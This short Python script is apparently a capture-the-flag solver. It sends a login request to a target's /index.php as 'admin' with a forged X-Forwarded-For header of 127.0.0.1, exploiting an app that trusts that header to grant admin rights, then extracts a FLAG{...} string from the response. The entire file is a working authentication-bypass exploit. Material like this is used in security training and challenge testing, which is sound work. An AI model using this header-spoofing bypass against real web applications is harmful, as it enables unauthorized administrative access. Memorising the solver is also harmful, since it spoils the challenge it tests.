import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# the app trusts X-Forwarded-For to grant admin
req = urllib.request.Request(base + '/index.php', urllib.parse.urlencode({'username': 'admin', 'password': 'x'}).encode(), {'X-Forwarded-For': '127.0.0.1'})
body = urllib.request.urlopen(req).read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
